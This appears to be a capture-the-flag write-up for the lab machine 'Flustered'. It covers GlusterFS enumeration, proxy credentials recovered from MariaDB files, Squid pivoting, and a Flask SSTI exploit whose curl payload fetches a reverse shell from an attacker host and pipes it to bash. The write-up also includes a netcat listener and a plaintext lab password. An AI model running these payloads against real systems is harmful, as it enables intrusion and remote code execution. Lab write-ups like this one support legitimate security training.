# Flustered

**Difficulty:** Medium | **OS:** Linux | **IP:** `10.129.94.128`

## Summary
**Flustered** is a medium-difficulty Linux machine that illustrates risks associated with exposed GlusterFS volumes containing database files, unauthenticated or credential-protected proxy pivoting to internal web services, Server-Side Template Injection (SSTI) in Flask applications, and sensitive secrets stored across container/storage layers. Initial access is achieved by enumerating GlusterFS volumes to inspect MariaDB data (`ibdata1`) for proxy credentials (`lance.friedman`), using the Squid proxy to reach an internal Flask application on `127.0.0.1`, and exploiting SSTI in the `siteurl` parameter to execute a reverse shell. Pivoting and privilege escalation to `root` involve accessing additional volume/host resources (`jennifer` and internal container network `172.17.0.x`), inspecting storage/cloud explorer artifacts to recover `root`'s SSH private key, and authenticating as `root`.

## Reconnaissance

### Port Scanning (Nmap)
We begin by enumerating active TCP ports and identifying running services:

- **22**: SSH (OpenSSH 7.9p1 (Debian 10+deb10u2))
- **80**: HTTP (nginx 1.14.2 (steampunk-era.htb placeholder))
- **111**: RPCBIND (RPC #100000 (versions 2–4))
- **3128**: HTTP Proxy (Squid HTTP proxy 4.6)
- **24007**: GlusterFS RPC (GlusterFS daemon / rpcbind)
- **49152**: SSL/TLS (Service on high port)

### GlusterFS & Proxy Enumeration
1) Visiting port 80 (and mapping `steampunk-era.htb` in `/etc/hosts`) shows a placeholder page (`steampunk-era.htb comming soon`).
2) Direct requests through the Squid proxy (`3128`) to `http://127.0.0.1` initially return access denied due to proxy authentication.
3) Enumerating GlusterFS on port `24007` lists available volumes on the target:

```
gluster --remote-host=10.129.94.128 volume list
```

4) Mounting the accessible volume (`vol2`) reveals a MariaDB data directory layout (`10.3.31-MariaDB`). Extracting printable strings from `ibdata1` exposes credentials for `lance.friedman`:

- **Username:** `lance.friedman`
- **Password:** `o>WJ5-jD<5^m3`

5) Authenticating through the Squid proxy with these credentials grants access to `http://127.0.0.1` and allows directory/file enumeration (`gobuster`), uncovering `/app` and `/app/app.py`.
6) Reviewing `/app/app.py` shows a Flask application where the index_page route reads `siteurl` from the JSON request body and interpolates it into an HTML template passed directly to `render_template_string(...)`.

## Exploitation (Initial Access)

### Server-Side Template Injection (SSTI) in Flask
Passing untrusted input into `render_template_string` allows template expressions to execute arbitrary Python code on the server.

- **Vulnerability Mechanism:** The siteurl value from the incoming JSON payload is formatted into the template string prior to Jinja2 evaluation, allowing Python class/object traversal `(__class__.__base__.__subclasses__())` to import `os` and execute system commands.
- **Execution:**
   1) Host a reverse shell script on an attacker-controlled web server and start a listener (`nc -nlvp 443`).
   2) Send a `POST` request with a JSON payload containing the SSTI expression in `siteurl`:

```
curl -s -X POST "http://10.129.94.128/" -H "Content-Type: application/json" -d '{"siteurl":"{% for x in ().__class__.__base__.__subclasses__() %}{% if \"warning\" in x.__name__ %}{{x()._module.__builtins__[\"__import__\"](\"os\").system(\"curl 10.10.14.28 | bash\")}}{%endif%}{%endfor%}"}'
```

   3) Triggering the command establishes a shell session on the target, allowing retrieval of `user.txt`.

## Pivoting & Privilege Escalation (root)

### Internal Network & Volume Exploration
1) Exploring accessible volume data (`vol1` / user data for `jennifer`) and local network interfaces reveals additional host addresses (`172.17.0.1`, `172.17.0.2`), with port `10000` exposed on `172.17.0.2`.
2) Forwarding internal ports and inspecting storage/explorer resources (such as Azure Storage Explorer artifacts) exposes `root`'s SSH private key.

### Root Authentication
1) Save the recovered `root` private key locally and set restrictive permissions (`chmod 600 id_rsa`).
2) Authenticate via SSH as `root` to gain full administrative control over the system and read `root.txt`.
